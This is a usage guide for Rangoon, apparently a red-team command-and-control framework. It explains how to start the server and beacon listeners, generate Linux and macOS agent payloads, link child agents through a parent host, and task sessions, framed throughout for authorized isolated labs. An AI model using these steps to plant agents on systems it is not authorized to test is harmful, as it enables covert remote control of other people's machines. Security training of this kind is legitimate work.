# Rangoon usage guide

Rangoon is intended for an isolated, authorized learning lab. The examples in
this guide use basic inventory commands so you can verify the framework before
trying other modules. Take VM snapshots before testing commands that change a
host, and do not expose the listener directly to the internet.

## 1. Prerequisites

- Go matching the version declared in `go.mod`
- A macOS or Linux machine for the server
- A macOS or Linux lab host or VM for the generated agent
- Network connectivity from the lab host to the server

From the repository root, verify the source tree before starting:

```sh
go version
go mod download
go test ./...
```

All commands in this guide assume the current directory is the Rangoon
repository root. The `generate` command checks for `go.mod` and will fail when
run elsewhere.

## 2. Choose the listener address

For a server and agent on the same computer, the local-only default is enough:

```sh
go run ./cmd/rangoon-server
```

For an agent in another VM or physical machine, bind the server to the lab
network and use the server machine's reachable LAN address in generated builds:

```sh
go run ./cmd/rangoon-server -addr 0.0.0.0:8443
```

`0.0.0.0` is a bind address. Do not put it in the agent URL. Find the actual
address of the Mac or Linux server, such as `192.168.0.204`, and test it from
the lab host:

```sh
curl -k https://192.168.0.204:8443/health
```

A successful response is:

```text
ok
```

If a VM cannot reach that endpoint, check its bridged/host-only network mode,
the host firewall, the IP address, and whether the server was started with a
non-loopback bind address.

## 3. Start the server

The server accepts these common flags:

```text
-addr        HTTPS listener address
-api-addr    operator API listener address
-state       PSK, TLS, token, audit, and operator state directory
-operator-password  set/rotate password login for the operator API
-tls-hosts   comma-separated TLS certificate names/IPs
-rotate-tls  regenerate server.crt/server.key using current TLS names/IPs
-listener-url public payload URL for the default listener
-config      JSON server config file
-no-api      disable the operator API
-no-console  run as a headless daemon
-no-listener do not create the default beacon listener
-no-restore-listeners do not restore saved beacon listeners from state
```

Example for a VM-accessible private listener:

```sh
go run ./cmd/rangoon-server -addr 0.0.0.0:8443 -state server-state
```

On first start, Rangoon creates a random PSK and self-signed TLS material in
the state directory. It also creates `server-state/operator-token` for the
operator API. Keep that directory private. Generated agents contain the PSK
that existed when they were built. If the PSK changes, regenerate those agents.

The server also writes operator visibility logs under `server-state/logs/`:

```text
server-state/logs/sessions.jsonl   session check-ins, metadata updates, removals
server-state/logs/tasks.jsonl      queued/sent/completed task lifecycle records
server-state/logs/results.jsonl    task result records
server-state/logs/operator_terminal.jsonl
                                    persisted UI terminal transcript, including help/errors
server-state/downloads/            server-side completed/partial downloaded files
server-state/uploads/              server-side staged upload files
```

These files are newline-delimited JSON and can be tailed while the server is
running.

You can run the team server without the embedded console and connect from a
separate client:

```sh
go run ./cmd/rangoon-server -addr 0.0.0.0:8443 -no-console
go run ./cmd/rangoon-client -url https://127.0.0.1:9443 -state server-state
```

Or use the terminal UI:

```sh
go run ./cmd/rangoon-tui -url https://127.0.0.1:9443 -state server-state
```

For the desktop operator UI, see `docs/UI.md`.

The client reads `server-state/operator-token` for bearer authentication and
pins `server-state/server.crt` for the API TLS connection. The API is loopback
only by default. See `docs/OPERATOR_API.md` for endpoint details.

You can also enable password login so a client does not need the token file:

```sh
go run ./cmd/rangoon-server -addr 0.0.0.0:8443 -no-console -operator-password='change-this-long-password'
go run ./cmd/rangoon-client -url https://127.0.0.1:9443 -ca server-state/server.crt -password='change-this-long-password'
```

The server stores only a bcrypt hash in
`server-state/operator-password.bcrypt`. The password is exchanged only with
the HTTPS API. For shared systems, prefer `-password-file` or the interactive
password prompt over putting the password directly in shell history.

For a client on another machine without SSH tunneling, bind the operator API to
the lab network and regenerate TLS material with the server's reachable IP or
DNS name in the certificate SAN list:

```sh
go run ./cmd/rangoon-server \
  -addr 0.0.0.0:8443 \
  -api-addr 0.0.0.0:9443 \
  -no-console \
  -operator-password='change-this-long-password' \
  -tls-hosts localhost,127.0.0.1,192.168.0.204 \
  -rotate-tls
```

Copy `server-state/server.crt` to the client machine, then connect from the
client machine:

```sh
go run ./cmd/rangoon-client \
  -url https://192.168.0.204:9443 \
  -ca server.crt \
  -password='change-this-long-password' \
  -name client-a
```

The TUI uses the same authentication flags:

```sh
go run ./cmd/rangoon-tui \
  -url https://192.168.0.204:9443 \
  -ca server.crt \
  -password='change-this-long-password' \
  -name client-a
```

Use the server DNS name in both `-tls-hosts` and `-url` if you prefer DNS over
an IP address. If you already had `server-state/server.crt` and
`server-state/server.key`, `-rotate-tls` is what refreshes them with the new
SAN list.

Use `-rotate-tls` only when you intentionally want to replace the API/listener
certificate, such as after the server IP or DNS name changes. For normal daily
starts, omit `-rotate-tls` so clients can keep trusting the same
`server-state/server.crt`.

Do not start a second server with `-rotate-tls` against the same `-state`
directory while an older server is still running. The new process can overwrite
`server-state/server.crt` on disk, while the older server continues serving the
old certificate from memory. New clients then fail with errors like:

```text
tls: failed to verify certificate: x509: certificate signed by unknown authority
possibly because of "x509: ECDSA verification failure"
```

Check whether the disk cert and live API cert match:

```sh
openssl x509 -in server-state/server.crt -noout -fingerprint -sha256 -ext subjectAltName

openssl s_client -connect 127.0.0.1:9443 -servername 127.0.0.1 -showcerts </dev/null 2>/dev/null \
  | openssl x509 -noout -fingerprint -sha256 -ext subjectAltName
```

If they differ, either restart the server and all clients with the current
`server-state/server.crt`, or export the live certificate and use it temporarily:

```sh
openssl s_client -connect 127.0.0.1:9443 -servername 127.0.0.1 -showcerts </dev/null 2>/dev/null \
  | openssl x509 -out live-server.crt

go run ./cmd/rangoon-client \
  -url https://127.0.0.1:9443 \
  -ca live-server.crt \
  -password='change-this-long-password'
```

Structured config is supported:

```sh
go run ./cmd/rangoon-server -config configs/server.example.json
```

## 4. Listener-first workflow

The operator API and beacon listeners are separate:

```text
9443 = operator API for rangoon-client/rangoon-tui
8443 = example beacon listener for generated agents
```

You can skip the default listener and create named beacon listeners from a
client. Saved listeners are still restored unless you also pass
`-no-restore-listeners`.

```sh
go run ./cmd/rangoon-server \
  -api-addr 0.0.0.0:9443 \
  -no-console \
  -no-listener \
  -operator-password='change-this-long-password' \
  -tls-hosts localhost,127.0.0.1,192.168.0.204 \
  -rotate-tls
```

For a completely listener-free API start, use both flags:

```sh
go run ./cmd/rangoon-server \
  -api-addr 0.0.0.0:9443 \
  -no-console \
  -no-listener \
  -no-restore-listeners \
  -operator-password='change-this-long-password'
```

Connect from a client:

```sh
go run ./cmd/rangoon-client \
  -url https://192.168.0.204:9443 \
  -ca server.crt \
  -password='change-this-long-password'
```

Create a named listener:

```text
rangoon> listener add lab-linux --type=https-beacon --bind=0.0.0.0:8443 --url=https://192.168.0.204:8443
rangoon> listeners
```

For listener bind addresses, `:8443` and `0.0.0.0:8443` both mean listen on
all local interfaces. The public URL must use the real IP or DNS name that the
agent can reach, for example `https://172.17.4.220:8443`.

Generate a payload from that listener:

```text
rangoon> generate --listener=lab-linux --os=linux --arch=arm64 --sleep=30 --jitter=0.3
```

Named listener definitions are saved in `server-state/operator-state.json`.
Closing `rangoon-ui` or `rangoon-client` does not stop server-side listeners.
When the server restarts, saved listener definitions are restored automatically.
Explicitly removing/deleting a listener stops that listener and removes its
saved definition.

The bind address is where the server listens. The public URL is what gets baked
into generated payloads. Do not use `0.0.0.0` as a payload URL.

Supported lab transports:

```text
https-beacon        HTTPS POST /api/v1/agent/checkin, default
https-mtls-beacon   HTTPS POST /api/v1/agent/checkin with required lab agent client cert
websocket-tls       WSS /api/v1/agent/stream carrier for the same encrypted envelope protocol
quic                QUIC/UDP carrier for the same encrypted envelope protocol
tcp-beacon          raw TCP carrier for the same encrypted envelope protocol
```

The path comes from the listener public URL. If no path is provided, Rangoon
uses the default path for that transport. For example:

```text
https://192.168.0.204:8443        -> POST /api/v1/agent/checkin
https://192.168.0.204:8443/lab    -> POST /lab
wss://192.168.0.204:8445          -> WSS /api/v1/agent/stream
wss://192.168.0.204:8445/lab-ws   -> WSS /lab-ws
quic://192.168.0.204:8446         -> no path
tcp://192.168.0.204:8447          -> no path
```

For backward compatibility, HTTPS listeners also accept legacy `POST /beacon`
and WebSocket listeners also accept legacy `GET /ws`.

Generated HTTP and WebSocket payload URLs include real protocol metadata:

```text
protocol=1
agent_version=<current agent version>
```

The server accepts missing query parameters for older payloads, but rejects an
unsupported `protocol` value.

Examples:

```text
rangoon> listener add lab-mtls --type=https-mtls-beacon --bind=0.0.0.0:8444 --url=https://192.168.0.204:8444
rangoon> listener add lab-ws --type=websocket-tls --bind=0.0.0.0:8445 --url=wss://192.168.0.204:8445
rangoon> listener add lab-quic --type=quic --bind=0.0.0.0:8446 --url=quic://192.168.0.204:8446
rangoon> listener add lab-tcp --type=tcp-beacon --bind=0.0.0.0:8447 --url=tcp://192.168.0.204:8447
rangoon> listener add lab-custom --type=https-beacon --bind=0.0.0.0:8447 --url=https://192.168.0.204:8447/lab
```

### TCP linked child payloads

`tcp-beacon` is the raw TCP transport. `link_tcp` is the parent-agent command
that accepts child `tcp-beacon` payloads and relays them to the server through
the parent session.

Workflow:

```text
parent agent -> normal listener -> Rangoon server
child agent  -> tcp://parent-host:8447 -> parent agent -> Rangoon server
```

Start the link listener on the parent session:

```text
rangoon> interact <parent-session>
agent> link_tcp 8447
```

Then generate the child payload with a `tcp-beacon` URL that points to the
parent host, not the Rangoon server:

```text
rangoon> generate --type=tcp-beacon --url=tcp://PARENT_HOST:8447 --os=linux --arch=amd64
```

Useful variants:

```text
agent> link_tcp 127.0.0.1 8447
agent> link_tcp stop 8447
```

For `https-mtls-beacon`, Rangoon stores lab agent certificate material in
`server-state/agent-ca.crt`, `server-state/agent-client.crt`, and
`server-state/agent-client.key`. The authenticated generator embeds the
authorized client certificate into the generated lab agent.

## 5. Generate an agent

Run `generate` inside the Rangoon console. Generator options use the
`--name=value` form.

Same platform as the server:

```text
rangoon> generate
```

Linux on an x86-64 VM:

```text
rangoon> generate --os=linux --arch=amd64 --sleep=30 --jitter=0.3 --url=https://192.168.0.204:8443 --out=out
```

Payload output format:

```text
rangoon> generate --os=linux --arch=amd64
rangoon> generate --os=darwin --arch=arm64
```

The current generator produces native executables only: ELF for Linux and Mach-O for macOS. Raw shellcode is not produced by the current generator.

Linux on ARM64:

```text
rangoon> generate --os=linux --arch=arm64 --sleep=30 --jitter=0.3 --url=https://192.168.0.204:8443 --out=out
```

macOS on Apple Silicon:

```text
rangoon> generate --os=darwin --arch=arm64 --url=https://192.168.0.204:8443 --out=out
```

macOS on Intel:

```text
rangoon> generate --os=darwin --arch=amd64 --url=https://192.168.0.204:8443 --out=out
```

Using a named listener:

```text
rangoon> generate --listener=lab-linux --os=darwin --arch=arm64
```

Check the destination architecture before choosing `--arch`:

```sh
uname -m
```

Use `amd64` for `x86_64`, and `arm64` for `arm64` or `aarch64`. Generated files
are written as `out/rangoon-<os>-<arch>` unless another output directory is
selected.

## 6. Run the generated agent in the lab

Copy the generated file to the matching lab host. On Linux or macOS, mark it
executable and start it in a terminal:

```sh
chmod +x rangoon-linux-arm64
./rangoon-linux-arm64
```

Keep the server console open. The initial connection and first check-in can
take up to the configured sleep interval.

## 7. Work with a session

List sessions and select one by its list number or ID prefix:

```text
rangoon> sessions
rangoon> interact 1
```

Start with basic read-only checks:

```text
agent(<session-id>)> info
agent(<session-id>)> pwd
agent(<session-id>)> ps
agent(<session-id>)> env
agent(<session-id>)> ls .
```

Safe future spawn-target checks are available with `rspawnto`. These commands
only inspect or store a path and arguments; they do not spawn a process and do
not inject:

```text
agent(<session-id>)> rspawnto
agent(<session-id>)> rspawnto check /bin/sleep 9999
agent(<session-id>)> rspawnto set /bin/sleep 9999
agent(<session-id>)> rspawnto reset
```

To intentionally start the configured command, use `rspawn`:

```text
agent(<session-id>)> rspawnto set /bin/sleep 9999
agent(<session-id>)> rspawn
agent(<session-id>)> rspawn status
agent(<session-id>)> rspawn stop
```

Inspect task state and return to the server prompt:

```text
agent(<session-id>)> tasks
agent(<session-id>)> jobs
agent(<session-id>)> jobkill t3
agent(<session-id>)> back
rangoon> jobs
```

Task states are `queued`, `sent`/`running`, `completed`, `failed`, `expired`,
and `cancelled`. A queued task is delivered on a later agent check-in.
`jobkill <task-id>` cancels a task only while it is still queued. Once a task
has been sent to the agent, the server cannot cancel it; that requires
agent-side cooperative cancellation for long-running tasks. API-submitted tasks
can also expire before delivery when `ttl_seconds` is set. Long output is
shortened in the console; complete output is retained under `logs/`.

Session records can be annotated and exported:

```text
agent(<session-id>)> note linux vm used for route testing
agent(<session-id>)> tags linux lab vm
agent(<session-id>)> back
rangoon> history linux
rangoon> export <session-id>
rangoon> clients
```

Use `-name` on `rangoon-client` or `rangoon-tui` to make the `clients` view
group all HTTP connections from that operator into one stable row:

```sh
go run ./cmd/rangoon-client -url https://192.168.0.204:9443 -ca server.crt -password='change-this-long-password' -name client-a
go run ./cmd/rangoon-tui -url https://192.168.0.204:9443 -ca server.crt -password='change-this-long-password' -name client-b
```

Command inventory help is available:

```text
agent(<session-id>)> modules
agent(<session-id>)> help modules
agent(<session-id>)> help both
agent(<session-id>)> help macos
agent(<session-id>)> help native
agent(<session-id>)> sysinfo
agent(<session-id>)> processes
agent(<session-id>)> interfaces
agent(<session-id>)> routes
agent(<session-id>)> disk_usage
agent(<session-id>)> service_status ssh
```

Sandboxed WASI modules are available with the `wasm` session command:

```sh
GOOS=wasip1 GOARCH=wasm go build -o hello.wasm ./examples/wasm/hello
```

```text
agent(<session-id>)> wasm ./hello.wasm one two
```

See `docs/WASM_MODULES.md` for the sandbox limits and module ABI.

BOF-style native object examples are under `bof/`. Compile the sample for the
Beacon OS, load the matching JSON manifest in the UI Script Manager, then run
the loaded command from a Beacon terminal:

```sh
cd bof
clang -target aarch64-linux-gnu -c -O1 -fno-pic -fno-stack-protector \
  -I linux \
  -o linux/sample.o \
  linux/sample.c
```

Load `bof/linux/sample.json` in the UI Script Manager, then run:

```text
agent(<session-id>)> sample-linux-bof hello-from-lab
```

Use the manifest and object that match the agent OS. Linux agents load ELF
`ET_REL` objects; macOS agents load Mach-O object files. See `bof/README.md`
for the SDK and the macOS/Linux compile commands.

Use `help` in the console for the complete command list and exact argument
forms. Some advanced commands can alter files, account startup settings, or
network behavior; use them only in a disposable lab you own or are authorized
to test. For the current macOS-focused module and command inventory, see
`docs/MACOS_INVENTORY.md`.

## 8. Terminal UI

`rangoon-tui` is a terminal dashboard over the operator API. It does not
replace the CLI client; keep `rangoon-client` as the fallback/reference
interface.

Views:

| Key | View |
|---|---|
| `1` | live sessions |
| `2` | current session tasks |
| `3` | queued/running jobs |
| `4` | operator API clients |
| `5` | session history/search |
| `6` | audit timeline |
| `7` | listener management |
| `8` | payload generation form |

Common keys:

| Key | Action |
|---|---|
| `j` / `k` or arrows | move selection |
| `enter` | select session |
| `l` | add listener in listener view |
| `x` | stop selected listener in listener view |
| `e` | enqueue a task on the current session |
| `n` | set current session note |
| `t` | set current session tags |
| `/` | set history search filter |
| `b` | build payload from the generator view |
| `r` | refresh/redraw |
| `q` / `Ctrl-C` | quit |

Recommended TUI workflow:

```text
7 -> l    create listener with name, bind address, and public URL
7 -> enter select listener
8 -> b    build payload using that listener
1 -> enter select session after the payload checks in
2 -> e    enqueue a task
```

Payload generation from the TUI runs on the client machine and must be started
from the Rangoon repository root, the same as the console `generate` command.

## 9. Files created on the server

Paths are relative to the directory where the server is started:

| Path | Purpose |
|---|---|
| `server-state/psk` | Server PSK used when generating agents |
| `server-state/server.crt` | Self-signed listener certificate |
| `server-state/server.key` | Listener private key |
| `server-state/operator-token` | Bearer token for the operator API/client |
| `server-state/operator-password.bcrypt` | Optional bcrypt hash for password login |
| `server-state/operator-state.json` | Persisted session notes, tags, task history |
| `server-state/audit.jsonl` | Append-only operator audit events |
| `out/` | Generated cross-platform agent binaries |
| `logs/` | Full per-session task output |
| `downloads/` | Operator-local copies synced from server-side downloads |
| `server-state/downloads/` | Server-side completed/partial downloaded files |
| `server-state/uploads/` | Server-side staged upload files |
| `exports/` | Session export JSON files |
| `~/.rangoon_history` | Interactive console command history |

Use a separate `-state` directory when you intentionally want an independent
lab environment. Do not share state directories or generated agents publicly.

## 10. Troubleshooting

### `connect: connection refused`

The IP was reachable, but nothing accepted the connection on that port. Confirm
the server is still running, it uses `-addr 0.0.0.0:8443` for remote VMs, and
the generated URL uses the server's real LAN IP rather than `127.0.0.1` or
`0.0.0.0`.

### Connection timeout

This usually indicates routing, VM network mode, or firewall filtering. Run the
`curl -k .../health` check from the same host that will run the agent.

### `exec format error`

The generated OS or architecture does not match the destination. Compare
`uname -s` and `uname -m` with the `--os` and `--arch` values.

### The health endpoint works, but no session appears

Confirm the agent URL includes `https://` and the correct port. If server state
was recreated after the agent was generated, rebuild the agent so it contains
the current PSK. Also allow at least one configured sleep interval for the
check-in.

### A session reports a stale agent version

Regenerate and replace the lab agent after protocol or task changes. The server
compares the agent's embedded version with the current protocol version.

### Generation says `go.mod` was not found

Restart the server from the Rangoon repository root. Generation invokes the Go
build from the server's current working directory.

## 11. Stop a lab run

Exit the server console with `exit` or `Ctrl-D`. Stop a foreground agent from
its own terminal with `Ctrl-C`. In headless server mode (`-no-console`), stop
the server with `Ctrl-C` or `SIGTERM`; Rangoon stops every beacon listener it
created, waits for those sockets to close, and then shuts down the operator API
before exiting.

Rangoon does not kill arbitrary processes that happen to use the same port. If
a restart still says `address already in use`, identify the owner manually:

```bash
lsof -nP -iTCP:8443 -sTCP:LISTEN
```

Review `logs/` and the server state directory after the exercise, and revert
disposable VMs to a known snapshot when needed.
